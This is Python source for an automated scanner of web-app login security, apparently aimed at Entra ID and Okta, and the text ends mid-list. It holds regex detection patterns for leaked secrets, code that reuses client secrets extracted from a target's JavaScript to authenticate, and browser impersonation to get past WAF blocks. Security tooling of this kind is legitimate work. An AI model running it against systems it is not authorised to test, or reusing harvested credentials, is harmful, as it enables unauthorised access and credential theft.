"""
Automatic End-to-End Security Scanner Module

This module provides a fully automatic security scanner that orchestrates
all stages of security testing without manual intervention.

Stages:
1. Discovery - Detect auth provider and extract metadata
2. Authentication - Obtain tokens automatically
3. Token Analysis - Analyze token security
4. OAuth Flow Security - Test OAuth implementation
5. IDOR Testing - Test cross-tenant isolation
6. Fuzzing - Test with attack vectors
7. Report Generation - Create comprehensive report

Author: Security Testing Framework
License: MIT
"""

import asyncio
import json
import logging
import shutil
from datetime import datetime
from pathlib import Path
from typing import Dict, List, Optional, Any

from .provider_detector import ProviderDetector, ProviderMetadata, AuthProvider
from .auto_auth import AutoAuthenticator, AuthCredentials, AuthToken, AuthMethod
from .scan_manager import ScanManager, ScanSession, ScanStage, ProgressTracker
from .http_client import AsyncHTTPClient
# DiscoveryEngine is handled internally by ProviderDetector; no direct import needed
from .token_analyzer import EntraTokenAnalyzer, SecurityRisk
from .flow_security import FlowSecurityTester
from .idor_tester import IDORTester, IDORSeverity
from .fuzzing.executor import FuzzingExecutor
from .fuzzing.payloads import PayloadGenerator
from .js_analyzer import JSAnalyzer


logger = logging.getLogger(__name__)


class AutoScanner:
    """
    Fully automatic end-to-end security scanner.
    
    Orchestrates all stages of security testing from discovery through
    reporting without requiring manual intervention.
    """
    
    # Profile configurations: (skip_stages, fuzz_aggressive, fuzz_parallel)
    PROFILES = {
        "quick": {
            "skip_stages": {"oauth_flow", "idor_testing", "fuzzing"},
            "description": "Discovery + Auth + Token analysis only",
        },
        "standard": {
            "skip_stages": set(),
            "description": "All 7 stages with standard fuzzing",
        },
        "deep": {
            "skip_stages": set(),
            "fuzz_aggressive": True,
            "fuzz_parallel": 10,
            "description": "All stages with aggressive fuzzing and extended timeouts",
        },
    }

    def __init__(
        self,
        credentials: Optional[AuthCredentials] = None,
        output_dir: Optional[Path] = None,
        http_client: Optional[AsyncHTTPClient] = None,
        interactive: bool = True,
        profile: str = "standard",
        skip_if_no_provider: bool = True,
    ):
        """
        Initialize auto scanner.

        Args:
            credentials: Optional authentication credentials
            output_dir: Output directory for scan results
            http_client: Optional HTTP client
            interactive: Allow interactive authentication
            profile: Scan profile (quick/standard/deep)
            skip_if_no_provider: Skip scan and don't create logs if no auth provider detected (default: True)
        """
        self.credentials = credentials
        self.scan_manager = ScanManager(output_dir)
        self.http_client = http_client or AsyncHTTPClient(
            rate_limit=5.0,
            verify_ssl=False,
            max_redirects=10,
        )
        self.interactive = interactive
        self.profile = self.PROFILES.get(profile, self.PROFILES["standard"])
        self.skip_if_no_provider = skip_if_no_provider
        
        # Initialize components
        self.provider_detector = ProviderDetector(http_client=self.http_client)
        self.authenticator = AutoAuthenticator(
            credentials=credentials,
            http_client=self.http_client,
            interactive=interactive,
        )
        self.js_analyzer = JSAnalyzer(http_client=self.http_client)
    
    # Default timeout per stage in seconds (5 minutes)
    STAGE_TIMEOUT = 300

    async def _run_stage_with_timeout(self, coro, stage_name: str, timeout: float = None):
        """Run a stage coroutine with a timeout. Returns result or None on timeout."""
        timeout = timeout or self.STAGE_TIMEOUT
        try:
            return await asyncio.wait_for(coro, timeout=timeout)
        except asyncio.TimeoutError:
            logger.warning(f"Stage '{stage_name}' timed out after {timeout}s")
            print(f"\n⚠️  Stage '{stage_name}' timed out after {timeout:.0f}s, moving on...")
            return None

    async def scan_url(self, url: str) -> Optional[ScanSession]:
        """
        Scan a single URL completely automatically.

        Args:
            url: Target URL to scan

        Returns:
            Completed scan session, or None if skipped (not Entra ID)
        """
        logger.info(f"Starting automatic scan for: {url}")

        print("\n" + "="*70)
        print(f"🔍 Scanning: {url}")
        print("="*70)

        # --- Pre-check: Run discovery BEFORE creating any session/folder ---
        try:
            discovery_result = await asyncio.wait_for(
                self.provider_detector.detect(url), timeout=120
            )
        except asyncio.TimeoutError:
            logger.warning(f"Discovery timed out for {url}")
            discovery_result = None
        except Exception as e:
            logger.error(f"Discovery failed for {url}: {e}")
            discovery_result = None

        # Check if an auth provider was detected (any provider, not just Entra)
        has_provider = (
            discovery_result
            and discovery_result.provider != AuthProvider.UNKNOWN
            and discovery_result.confidence >= 0.3
        )

        if not has_provider and self.skip_if_no_provider:
            provider_name = discovery_result.provider.value if discovery_result else "unknown"
            confidence = discovery_result.confidence if discovery_result else 0.0
            print(f"\n⏭️  No auth provider detected ({provider_name}, {confidence:.0%}) - skipping")
            print("    Use --force-scan to scan anyway\n")
            return None  # No folder created, nothing to clean up

        if not has_provider:
            # --force-scan mode: create a minimal discovery result
            print(f"\n⚠️  No auth provider detected but --force-scan active, scanning anyway")
            if not discovery_result:
                discovery_result = ProviderMetadata(
                    provider=AuthProvider.UNKNOWN, confidence=0.0,
                )

        # --- Entra target confirmed (or --force-scan): NOW create session folder ---
        session = self.scan_manager.create_session(url)
        progress = ProgressTracker(session)
        skip_stages = self.profile.get("skip_stages", set())

        print(f"   Profile: {self.profile.get('description', 'standard')}\n")

        try:
            # Save discovery results
            session.save_stage_result(ScanStage.DISCOVERY, discovery_result.to_dict())
            session.metadata.provider = discovery_result.provider.value
            session.save_metadata()
            progress.update_stage(ScanStage.DISCOVERY, 1.0, "Discovery complete")

            # Client-side JS/HTML security scan (runs regardless of provider detection)
            client_side_findings = await self._run_stage_with_timeout(
                self._scan_client_side_security(url, session, progress),
                "Client-Side Scan", 60
            ) or []
            if client_side_findings:
                # Save as part of discovery results and count findings
                disc_data = session.load_stage_result(ScanStage.DISCOVERY) or {}
                disc_data["client_side_findings"] = client_side_findings
                session.save_stage_result(ScanStage.DISCOVERY, disc_data)
                for finding in client_side_findings:
                    sev = finding.get("severity", "info").lower()
                    if sev == "critical":
                        session.metadata.critical_findings += 1
                    elif sev == "high":
                        session.metadata.high_findings += 1
                    elif sev == "medium":
                        session.metadata.medium_findings += 1
                    elif sev == "low":
                        session.metadata.low_findings += 1
                session.metadata.total_findings += len(client_side_findings)
                session.save_metadata()
                print(f"   🔍 Client-side scan: {len(client_side_findings)} findings")

            # Stage 1.5: JavaScript credential extraction + encryption collapse detection
            js_result = await self._run_stage_with_timeout(
                self._stage_js_analysis(url, session, progress),
                "JS Analysis", 120,
            ) or {}
            if js_result.get("findings"):
                disc_data = session.load_stage_result(ScanStage.DISCOVERY) or {}
                disc_data["js_analysis"] = js_result
                session.save_stage_result(ScanStage.DISCOVERY, disc_data)
                for finding in js_result["findings"]:
                    sev = finding.get("severity", "info").lower()
                    if sev == "critical":
                        session.metadata.critical_findings += 1
                    elif sev == "high":
                        session.metadata.high_findings += 1
                    elif sev == "medium":
                        session.metadata.medium_findings += 1
                    elif sev == "low":
                        session.metadata.low_findings += 1
                session.metadata.total_findings += len(js_result["findings"])
                session.save_metadata()
                print(f"   🔑 JS analysis: {len(js_result['findings'])} findings "
                      f"({js_result.get('js_files_analyzed', 0)} files, "
                      f"{js_result.get('encrypted_configs_found', 0)} decrypted configs)")
            # If JS analysis extracted Azure AD credentials, inject them into the authenticator
            if js_result.get("extracted_credentials"):
                creds = js_result["extracted_credentials"]
                existing = self.authenticator.credentials or AuthCredentials()
                self.authenticator.credentials = AuthCredentials(
                    client_id=creds.get("client_id") or existing.client_id,
                    client_secret=creds.get("client_secret") or existing.client_secret,
                    tenant_id=creds.get("tenant_id") or existing.tenant_id,
                    username=existing.username,
                    password=existing.password,
                    scope=existing.scope,
                )
                logger.info("JS analysis extracted Azure AD credentials — authenticator updated")
                print("   ✅ Azure AD client_secret extracted from JS — injecting into auth stage")

            # Stage 2: Authentication (always attempted — fails gracefully if no endpoints)
            auth_result = None
            progress.update_stage(ScanStage.AUTHENTICATION, 0.0, "Attempting authentication...")
            try:
                auth_result = await self._run_stage_with_timeout(
                    self._stage_authentication(url, discovery_result, session, progress),
                    "Authentication", 180
                )
                if auth_result:
                    progress.update_stage(ScanStage.AUTHENTICATION, 1.0, "Authentication successful")
                else:
                    print("⚠️  Authentication unsuccessful — continuing with unauthenticated tests")
                    session.save_stage_result(ScanStage.AUTHENTICATION, {"skipped": "auth failed"})
            except Exception as auth_err:
                logger.warning(f"Authentication failed: {auth_err}")
                print(f"\n⚠️  Authentication failed: {auth_err}")
                print("    Continuing with unauthenticated tests...\n")
                session.save_stage_result(ScanStage.AUTHENTICATION, {"error": str(auth_err)})

            # Stage 3: Token Analysis (requires auth)
            if auth_result:
                progress.update_stage(ScanStage.TOKEN_ANALYSIS, 0.0, "Analyzing token security...")
                token_analysis = await self._run_stage_with_timeout(
                    self._stage_token_analysis(auth_result, session, progress),
                    "Token Analysis", 60
                )
                progress.update_stage(ScanStage.TOKEN_ANALYSIS, 1.0, "Token analysis complete")
            else:
                print("⚠️  Skipping token analysis (no token available)")
                session.save_stage_result(ScanStage.TOKEN_ANALYSIS, {"skipped": "no token"})

            # Stage 4: OAuth Flow Security (always attempted with whatever metadata is available)
            if "oauth_flow" in skip_stages:
                print("⏭️  Skipping OAuth flow testing (profile)")
                session.save_stage_result(ScanStage.OAUTH_FLOW, {"skipped": "profile"})
            else:
                progress.update_stage(ScanStage.OAUTH_FLOW, 0.0, "Testing OAuth flow security...")
                oauth_result = await self._run_stage_with_timeout(
                    self._stage_oauth_flow(discovery_result, auth_result, session, progress),
                    "OAuth Flow", 300
                )
                progress.update_stage(ScanStage.OAUTH_FLOW, 1.0, "OAuth flow testing complete")

            # Stage 5: IDOR Testing (requires auth for cross-tenant tests)
            if "idor_testing" in skip_stages:
                print("⏭️  Skipping IDOR testing (profile)")
                session.save_stage_result(ScanStage.IDOR_TESTING, {"skipped": "profile"})
            elif auth_result:
                progress.update_stage(ScanStage.IDOR_TESTING, 0.0, "Testing IDOR vulnerabilities...")
                idor_result = await self._run_stage_with_timeout(
                    self._stage_idor_testing(url, auth_result, session, progress),
                    "IDOR Testing", 300
                )
                progress.update_stage(ScanStage.IDOR_TESTING, 1.0, "IDOR testing complete")
            else:
                print("⚠️  Skipping IDOR testing (requires authentication)")
                session.save_stage_result(ScanStage.IDOR_TESTING, {"skipped": "no token"})

            # Stage 6: Fuzzing (can run partially without auth)
            if "fuzzing" in skip_stages:
                print("⏭️  Skipping fuzzing (profile)")
                session.save_stage_result(ScanStage.FUZZING, {"skipped": "profile"})
            else:
                progress.update_stage(ScanStage.FUZZING, 0.0, "Fuzzing endpoints...")
                fuzz_timeout = 900 if self.profile.get("fuzz_aggressive") else 600
                fuzzing_result = await self._run_stage_with_timeout(
                    self._stage_fuzzing(url, auth_result, discovery_result, session, progress),
                    "Fuzzing", fuzz_timeout
                )
                progress.update_stage(ScanStage.FUZZING, 1.0, "Fuzzing complete")

            # Stage 7: Report Generation
            progress.update_stage(ScanStage.REPORT, 0.0, "Generating report...")
            await self._stage_report_generation(session, progress)
            progress.update_stage(ScanStage.REPORT, 1.0, "Report generated")

            # Mark scan as completed
            session.metadata.status = "completed"
            session.metadata.end_time = datetime.utcnow()
            session.save_metadata()

            # Print summary
            print()
            progress.print_summary()

            return session

        except Exception as e:
            logger.error(f"Scan failed: {e}", exc_info=True)
            session.metadata.status = "failed"
            session.metadata.error_message = str(e)
            session.metadata.end_time = datetime.utcnow()
            session.save_metadata()

            print(f"\n❌ Scan failed: {e}\n")
            raise
    
    async def resume_scan(self, scan_dir: Path) -> ScanSession:
        """
        Resume a previously interrupted scan.

        Loads the scan session from disk and re-runs only stages that
        haven't completed yet.

        Args:
            scan_dir: Path to the existing scan directory

        Returns:
            Completed scan session
        """
        session = self.scan_manager.load_session(scan_dir)
        if not session:
            raise ValueError(f"Could not load scan session from {scan_dir}")

        completed = set(session.metadata.completed_stages)
        url = session.url
        skip_stages = self.profile.get("skip_stages", set())

        print("\n" + "="*70)
        print(f"🔄 Resuming scan: {url}")
        print(f"   Scan ID: {session.scan_id}")
        print(f"   Already completed: {', '.join(completed) if completed else 'none'}")
        print("="*70 + "\n")

        progress = ProgressTracker(session)

        try:
            # Stage 1: Discovery
            discovery_result = None
            if ScanStage.DISCOVERY.value in completed:
                print("✅ Stage 1: Discovery (already done)")
                disc_data = session.load_stage_result(ScanStage.DISCOVERY)
                if disc_data and "error" not in disc_data and "skipped" not in disc_data:
                    discovery_result = await self.provider_detector.detect(url)
            else:
                progress.update_stage(ScanStage.DISCOVERY, 0.0, "Starting discovery...")
                discovery_result = await self._run_stage_with_timeout(
                    self._stage_discovery(url, session, progress), "Discovery", 120
                )
                if not discovery_result:
                    session.save_stage_result(ScanStage.DISCOVERY, {"error": "Discovery failed"})

            # Stage 2: Authentication
            auth_result = None
            if ScanStage.AUTHENTICATION.value in completed:
                print("✅ Stage 2: Authentication (already done)")
            elif discovery_result:
                try:
                    auth_result = await self._run_stage_with_timeout(
                        self._stage_authentication(url, discovery_result, session, progress),
                        "Authentication", 180
                    )
                except Exception as auth_err:
                    logger.warning(f"Authentication failed on resume: {auth_err}")
                    print(f"\n⚠️  Authentication failed: {auth_err}")

            # Stage 3: Token Analysis
            if ScanStage.TOKEN_ANALYSIS.value in completed:
                print("✅ Stage 3: Token Analysis (already done)")
            elif auth_result:
                await self._run_stage_with_timeout(
                    self._stage_token_analysis(auth_result, session, progress),
                    "Token Analysis", 60
                )
            else:
                session.save_stage_result(ScanStage.TOKEN_ANALYSIS, {"skipped": "no token"})

            # Stage 4: OAuth Flow
            if ScanStage.OAUTH_FLOW.value in completed:
                print("✅ Stage 4: OAuth Flow (already done)")
            elif "oauth_flow" in skip_stages:
                session.save_stage_result(ScanStage.OAUTH_FLOW, {"skipped": "profile"})
            elif discovery_result:
                await self._run_stage_with_timeout(
                    self._stage_oauth_flow(discovery_result, auth_result, session, progress),
                    "OAuth Flow", 300
                )

            # Stage 5: IDOR Testing
            if ScanStage.IDOR_TESTING.value in completed:
                print("✅ Stage 5: IDOR Testing (already done)")
            elif "idor_testing" in skip_stages:
                session.save_stage_result(ScanStage.IDOR_TESTING, {"skipped": "profile"})
            elif auth_result:
                await self._run_stage_with_timeout(
                    self._stage_idor_testing(url, auth_result, session, progress),
                    "IDOR Testing", 300
                )

            # Stage 6: Fuzzing
            if ScanStage.FUZZING.value in completed:
                print("✅ Stage 6: Fuzzing (already done)")
            elif "fuzzing" in skip_stages:
                session.save_stage_result(ScanStage.FUZZING, {"skipped": "profile"})
            else:
                await self._run_stage_with_timeout(
                    self._stage_fuzzing(url, auth_result, discovery_result, session, progress),
                    "Fuzzing", 600
                )

            # Stage 7: Report (always regenerate)
            progress.update_stage(ScanStage.REPORT, 0.0, "Regenerating report...")
            await self._stage_report_generation(session, progress)
            progress.update_stage(ScanStage.REPORT, 1.0, "Report generated")

            session.metadata.status = "completed"
            session.metadata.end_time = datetime.utcnow()
            session.save_metadata()

            print()
            progress.print_summary()
            return session

        except Exception as e:
            logger.error(f"Resume scan failed: {e}", exc_info=True)
            session.metadata.status = "failed"
            session.metadata.error_message = str(e)
            session.save_metadata()
            raise

    async def scan_multiple_urls(
        self,
        urls: List[str],
        max_parallel: int = 5
    ) -> List[Optional[ScanSession]]:
        """
        Scan multiple URLs in parallel.

        Args:
            urls: List of URLs to scan
            max_parallel: Maximum parallel scans

        Returns:
            List of scan sessions (None entries = skipped, no provider found)
        """
        logger.info(f"Starting parallel scan of {len(urls)} URLs (max_parallel={max_parallel})")

        print("\n" + "="*70)
        print(f"🔍 Scanning {len(urls)} URLs (max {max_parallel} parallel)")
        print("="*70 + "\n")

        semaphore = asyncio.Semaphore(max_parallel)

        async def _scan_one(url: str) -> Optional[ScanSession]:
            async with semaphore:
                try:
                    return await self.scan_url(url)  # Returns None if skipped
                except Exception as e:
                    logger.error(f"Scan failed for {url}: {e}")
                    return None

        tasks = [_scan_one(url) for url in urls]
        results = await asyncio.gather(*tasks, return_exceptions=True)

        # Collect sessions (filter out exceptions)
        sessions = []
        for r in results:
            if isinstance(r, ScanSession):
                sessions.append(r)
            elif r is None:
                sessions.append(None)  # skipped
            else:
                sessions.append(None)  # exception

        valid = [s for s in sessions if s is not None]
        skipped = len(sessions) - len(valid)

        # Print summary
        print("\n" + "="*70)
        print("📊 BATCH SCAN SUMMARY")
        print("="*70)
        print(f"Total URLs: {len(urls)}")
        print(f"Completed: {sum(1 for s in valid if s.metadata.status == 'completed')}")
        print(f"Failed: {sum(1 for s in valid if s.metadata.status == 'failed')}")
        if skipped > 0:
            print(f"Skipped (not Entra ID): {skipped}")
        print(f"Total Findings: {sum(s.metadata.total_findings for s in valid)}")
        print("="*70 + "\n")

        return sessions
    
    async def _stage_discovery(
        self,
        url: str,
        session: ScanSession,
        progress: ProgressTracker
    ) -> Optional[ProviderMetadata]:
        """Execute discovery stage. Returns None if no auth provider detected."""
        try:
            progress.update_stage(ScanStage.DISCOVERY, 0.3, "Detecting auth provider...")

            # Detect provider
            metadata = await self.provider_detector.detect(url)

            # Skip only if no auth provider detected at all
            if metadata.provider == AuthProvider.UNKNOWN or metadata.confidence < 0.3:
                progress.update_stage(
                    ScanStage.DISCOVERY, 1.0,
                    f"No auth provider ({metadata.provider.value}, confidence: {metadata.confidence:.0%}) - skipping"
                )
                return None

            progress.update_stage(
                ScanStage.DISCOVERY, 0.6,
                f"Found: {metadata.provider.value} (confidence: {metadata.confidence:.0%})"
            )

            # Extract endpoints
            if metadata.authorization_endpoint:
                progress.update_stage(
                    ScanStage.DISCOVERY, 0.8,
                    f"Endpoints: {len([e for e in [metadata.authorization_endpoint, metadata.token_endpoint, metadata.device_authorization_endpoint] if e])} discovered"
                )

            # Save results
            session.save_stage_result(ScanStage.DISCOVERY, metadata.to_dict())
            session.metadata.provider = metadata.provider.value
            session.save_metadata()

            # Display info
            if metadata.client_id:
                progress.update_stage(
                    ScanStage.DISCOVERY, 0.9,
                    f"Client ID: {metadata.client_id[:20]}..."
                )

            return metadata

        except Exception as e:
            logger.error(f"Discovery stage failed: {e}")
            raise

    async def _stage_js_analysis(
        self,
        url: str,
        session: ScanSession,
        progress: ProgressTracker,
    ) -> Dict[str, Any]:
        """
        Stage 1.5 — Client-Side Encryption Collapse Analysis.

        Downloads JS bundles and hunts for:
          - atob() passphrases + CryptoJS.AES.decrypt() encrypted configs
          - Hardcoded Azure AD client_secret / HMAC keys / RSA keys / Direct Line tokens
          - Hybrid RSA-OAEP + AES-CBC encryption schemes (forgeable requests)

        On success, injects extracted Azure AD credentials into the authenticator
        so Stage 2 (Authentication) can use client_credentials automatically.
        """
        progress.update_stage(ScanStage.DISCOVERY, 0.55, "Analysing JavaScript bundles...")
        try:
            result = await self.js_analyzer.analyze(url)

            output: Dict[str, Any] = {
                "js_files_analyzed":        result.js_files_analyzed,
                "encrypted_configs_found":  len(result.encrypted_configs),
                "secrets_found":            len(result.secrets),
                "encryption_schemes_found": len(result.encryption_schemes),
                "findings":                 result.findings,
                "azure_tokens": [
                    {
                        "success":               t.success,
                        "client_id":             t.client_id,
                        "tenant_id":             t.tenant_id,
                        "token_endpoint":        t.token_endpoint,
                        "roles":                 t.roles,
                        "scopes":                t.scopes,
                        "expires_in":            t.expires_in,
                        "error":                 t.error,
                    }
                    for t in result.azure_tokens
                ],
            }

            if result.extracted_client_id or result.extracted_client_secret:
                output["extracted_credentials"] = {
                    "client_id":     result.extracted_client_id,
                    "client_secret": result.extracted_client_secret,
                    "tenant_id":     result.extracted_tenant_id,
                }

            progress.update_stage(
                ScanStage.DISCOVERY, 0.95,
                f"JS analysis done: {len(result.findings)} findings, "
                f"{result.js_files_analyzed} files",
            )
            return output

        except Exception as exc:
            logger.error(f"_stage_js_analysis failed: {exc}")
            return {}

    async def _scan_client_side_security(
        self,
        url: str,
        session: ScanSession,
        progress: ProgressTracker
    ) -> List[Dict[str, Any]]:
        """
        Scan the target page HTML and JavaScript for client-side security issues.

        Checks:
        - MSAL.js / ADAL.js detection and version fingerprinting
        - Leaked client_secret, API keys, tokens in HTML/JS
        - localStorage/sessionStorage token storage patterns
        - Hardcoded credentials in inline scripts
        - Cookie security attributes (HttpOnly, Secure, SameSite)
        """
        import re
        findings = []

        try:
            progress.update_stage(ScanStage.DISCOVERY, 0.65, "Scanning page for client-side leaks...")
            response = await self.http_client.get(url)
            html = response.body or ""
            resp_headers = response.headers

            # If WAF-blocked, retry with curl_cffi for client-side scanning
            if (
                response.status_code == 403
                and ("cloudflare" in html.lower() or "blocked" in html.lower())
            ):
                try:
                    from curl_cffi import requests as cffi_requests
                    import asyncio
                    loop = asyncio.get_event_loop()
                    cffi_resp = await loop.run_in_executor(
                        None,
                        lambda: cffi_requests.get(
                            url, impersonate="chrome",
                            allow_redirects=True, timeout=15, verify=False,
                        ),
                    )
                    html = cffi_resp.text or ""
                    resp_headers = dict(cffi_resp.headers)
                    logger.info(f"curl_cffi bypassed WAF for client-side scan: {url}")
                except (ImportError, Exception) as e:
                    logger.debug(f"curl_cffi fallback failed for client-side: {e}")

            if not html:
                return findings

            html_lower = html.lower()

            # --- 1. Auth library detection and version fingerprinting ---
            auth_libs = {
                r'msal[\.-]browser[/@]?([\d.]+)?': ("MSAL.js (Browser)", "msal-browser"),
                r'msal[\.-]angular[/@]?([\d.]+)?': ("MSAL.js (Angular)", "msal-angular"),
                r'msal[\.-]react[/@]?([\d.]+)?': ("MSAL.js (React)", "msal-react"),
                r'msal[\.-]node[/@]?([\d.]+)?': ("MSAL.js (Node)", "msal-node"),
                r'msal[/@]([\d.]+)': ("MSAL.js", "msal"),
                r'adal[\.-]?([\d.]+)?\.(?:min\.)?js': ("ADAL.js (DEPRECATED)", "adal"),
                r'adal[\.-]angular': ("ADAL.js Angular (DEPRECATED)", "adal-angular"),
                # Okta SDKs
                r'@okta/okta-auth-js[/@]?([\d.]+)?': ("Okta Auth JS", "okta-auth-js"),
                r'@okta/okta-react[/@]?([\d.]+)?': ("Okta React SDK", "okta-react"),
                r'@okta/okta-angular[/@]?([\d.]+)?': ("Okta Angular SDK", "okta-angular"),
                r'@okta/okta-vue[/@]?([\d.]+)?': ("Okta Vue SDK", "okta-vue"),
                r'okta-signin-widget[/@]?([\d.]+)?': ("Okta Sign-In Widget", "okta-signin-widget"),
            }

            for pattern, (lib_name, lib_key) in auth_libs.items():
                match = re.search(pattern, html, re.IGNORECASE)
                if match:
                    version = match.group(1) if match.lastindex and match.group(1) else "unknown"
                    is_adal = "adal" in lib_key.lower()
                    severity = "high" if is_adal else "info"
                    msg = f"Detected {lib_name} (version: {version})"
                    if is_adal:
                        msg += ". ADAL is deprecated and no longer receives security patches — migrate to MSAL."
                    findings.append({
                        "type": "auth_library_detected",
                        "severity": severity,
                        "message": msg,
                        "library": lib_key,
                        "version": version,
                        "recommendation": "Migrate to MSAL.js v2+ and keep dependencies updated" if is_adal
                            else "Ensure library is up-to-date and check for known CVEs",
                    })

            # --- 2. Client secret / API key leaks in HTML and inline JS ---
            secret_patterns = {
                r'client[_-]?secret\s*[=:]\s*["\']([^"\']{8,})["\']': (
                    "client_secret", "critical",
                    "Client secret exposed in client-side code! This allows anyone to impersonate the application."
                ),
                r'(?:api[_-]?key|apikey)\s*[=:]\s*["\']([^"\']{16,})["\']': (
                    "api_key", "high",
                    "API key found in client-side code. Keys should be server-side only."
                ),
                r'(?:app[_-]?secret|application[_-]?secret)\s*[=:]\s*["\']([^"\']{8,})["\']': (
                    "app_secret", "critical",
                    "Application secret found in client-side code."
                ),
                r'(?:password|passwd|pwd)\s*[=:]\s*["\']([^"\']{8,64})["\']': (
                    "hardcoded_password", "critical",
                    "Hardcoded password found in client-side code."
                ),
                r'Bearer\s+eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+': (
                    "exposed_jwt", "critical",
                    "JWT bearer token found hardcoded in page source. Tokens should never be embedded in HTML."
                ),
                r'(?:access[_-]?token|accesstoken)\s*[=:]\s*["\']eyJ[A-Za-z0-9_-]+': (
                    "exposed_access_token", "critical",
                    "Access token literal found in client-side code."
                ),
                r'(?:refresh[_-]?token|refreshtoken)\s*[=:]\s*["\']([^"\']{20,})["\']': (
                    "exposed_refresh_token", "critical",
                    "Refresh token found in client-side code. This grants persistent access."
                ),
                # Azure-specific secrets
                r'DefaultEndpointsProtocol=https;AccountName=([^;]+);AccountKey=([^;]+)': (
                    "azure_storage_connection_string", "critical",
                    "Azure Storage connection string with account key exposed. Full read/write access to storage."
                ),
                r'(?:sv=\d{4}-\d{2}-\d{2}&(?:ss|srt|se|sp|sig)=[^"\'&\s]{10,})': (
                    "azure_sas_token", "high",
                    "Azure Shared Access Signature (SAS) token found in client-side code."
                ),
                r'(?:Endpoint=sb://[^;]+;SharedAccessKeyName=[^;]+;SharedAccessKey=[^"\']+)': (
                    "azure_servicebus_connection", "critical",
                    "Azure Service Bus connection string exposed."
                ),
                # AWS keys
                r'(?:AKIA[0-9A-Z]{16})': (
                    "aws_access_key", "critical",
                    "AWS access key ID found in client-side code."
                ),
                # Google
                r'AIza[0-9A-Za-z_-]{35}': (
                    "google_api_key", "high",
                    "Google API key found in client-side code."
                ),
                # Generic high-entropy secrets
                r'(?:PRIVATE[_-]?KEY|private_key)\s*[=:]\s*["\']([^"\']{20,})["\']': (
                    "private_key", "critical",
                    "Private key found in client-side code."
                ),
                r'(?:connection[_-]?string|connstring|connectionstring)\s*[=:]\s*["\']([^"\']{20,})["\']': (
                    "connection_string", "critical",
                    "Database/service connection string found in client-side code."
                ),
                # Okta API token (SSWS prefix)
                r'SSWS\s+([a-zA-Z0-9_-]{42})': (
                    "okta_api_token", "critical",
                    "Okta API token (SSWS) found in client-side code. This grants admin-level API access."
                ),
            }

            # Extract inline scripts for targeted scanning
            inline_scripts = re.findall(r'<script[^>]*>(.*?)</script>', html, re.DOTALL | re.IGNORECASE)
            scan_text = html  # Scan full HTML including inline scripts

            # --- 2b. Fetch external JS files and scan them for secrets ---
            progress.update_stage(ScanStage.DISCOVERY, 0.68, "Fetching external JS files...")
            external_js_urls = re.findall(
                r'<script[^>]+src\s*=\s*["\']([^"\']+\.js(?:\?[^"\']*)?)["\']',
                html, re.IGNORECASE
            )
            # Resolve relative URLs and deduplicate
            from urllib.parse import urljoin
            seen_js = set()
            resolved_js_urls = []
            for js_url in external_js_urls:
                full_url = urljoin(url, js_url)
                if full_url not in seen_js:
                    seen_js.add(full_url)
                    resolved_js_urls.append(full_url)

            # Limit: max 20 external JS files, skip known CDN libraries
            CDN_SKIP = [
                # Common JS libraries
                "jquery", "bootstrap", "angular.min", "react.production",
                "vue.min", "lodash", "moment.min", "d3.min",
                # Analytics / tracking
                "cloudflareinsights", "beacon.min", "analytics",
                "gtag", "gtm", "google-analytics", "hotjar",
                # Microsoft auth CDN (login page framework - not app code)
                "aadcdn.msftauth.net", "aadcdn.msauth.net", "aadcdn.msauthimages.net",
                "login.microsoftonline.com", "login.windows.net", "login.live.com",
                # Okta CDN (sign-in widget framework - not app code)
                "global.oktacdn.com", "ok1static.oktacdn.com", "ok2static.oktacdn.com",
            ]
            app_js_urls = []
            for js_url in resolved_js_urls:
                js_lower = js_url.lower()
                if not any(cdn in js_lower for cdn in CDN_SKIP):
                    app_js_urls.append(js_url)

            fetched_js_count = 0
            js_scan_text = ""
            MAX_JS_FILES = 20
            MAX_JS_SIZE = 512 * 1024  # 512KB per file
            for js_url in app_js_urls[:MAX_JS_FILES]:
                try:
                    js_resp = await self.http_client.get(js_url)
                    if js_resp.is_success() and js_resp.body:
                        js_body = js_resp.body[:MAX_JS_SIZE]
                        js_scan_text += f"\n/* === {js_url} === */\n{js_body}"
                        fetched_js_count += 1
                except Exception:
                    continue

            if fetched_js_count > 0:
                scan_text += js_scan_text
                logger.info(f"Fetched {fetched_js_count} external JS files for secret scanning")

            def _is_likely_false_positive(value: str, secret_type: str) -> bool:
                """Filter out i18n strings, error codes, JS identifiers, etc."""
                v = value.strip()
                vl = v.lower()
                # Pure numbers (error codes like 80041012)
                if v.replace("-", "").replace(".", "").isdigit():
                    return True
                # Sentences (i18n strings have spaces and common words)
                if " " in v and len(v.split()) >= 3:
                    return True
                # Very common JS placeholder values and UI strings
                if vl in ("password", "undefined", "null", "true", "false",
                          "required", "optional", "hidden", "text",
                          "forgotpassword", "forgot_password", "resetpassword",
                          "reset_password", "changepassword", "change_password",
                          "newpassword", "new_password", "oldpassword", "old_password",
                          "confirmpassword", "confirm_password", "showpassword",
                          "enterpassword", "enter_password", "setpassword",
                          "passwordexpired", "password_expired", "passwordreset",
                          "updatepassword", "passwordchanged", "passwordwarning"):
                    return True
                # CamelCase JS identifiers (method/function names like acquireTokenByRefreshToken)
                if re.match(r'^[a-zA-Z][a-zA-Z0-9]*$', v) and any(
                    c.isupper() for c in v[1:]
                ):
                    return True
                # JS code: snake_case identifiers with common code words
                code_words = ["acquire", "cache", "client", "manager", "handler",
                              "get", "set", "fetch", "request", "response",
                              "provider", "factory", "service", "helper"]
                if any(cw in vl for cw in code_words):
                    return True
                # Space-separated token type lists (e.g. "id_token token refresh_token")
                token_types = {"id_token", "access_token", "refresh_token", "token",
                               "code", "bearer", "authorization_code"}
                if " " in v and all(w in token_types for w in v.split()):
                    return True
                return False

            for pattern, (secret_type, severity, description) in secret_patterns.items():
                raw_matches = re.findall(pattern, scan_text, re.IGNORECASE)
                # Filter out false positives for password/secret matches
                matches = []
                for m in raw_matches:
                    val = m if isinstance(m, str) else (m[0] if isinstance(m, tuple) else str(m))
                    if not _is_likely_false_positive(val, secret_type):
                        matches.append(val)
                if matches:
                    # Mask the actual secret value in the finding
                    sample = matches[0] if isinstance(matches[0], str) else str(matches[0])
                    masked = sample[:4] + "****" + sample[-4:] if len(sample) > 8 else "****"
                    findings.append({
                        "type": f"leaked_{secret_type}",
                        "severity": severity,
                        "message": f"{description} Found {len(matches)} occurrence(s). Sample: {masked}",
                        "recommendation": "Remove secrets from client-side code immediately. Use server-side token handling.",
                        "count": len(matches),
                    })

            # --- 3. localStorage/sessionStorage token storage detection ---
            storage_patterns = [
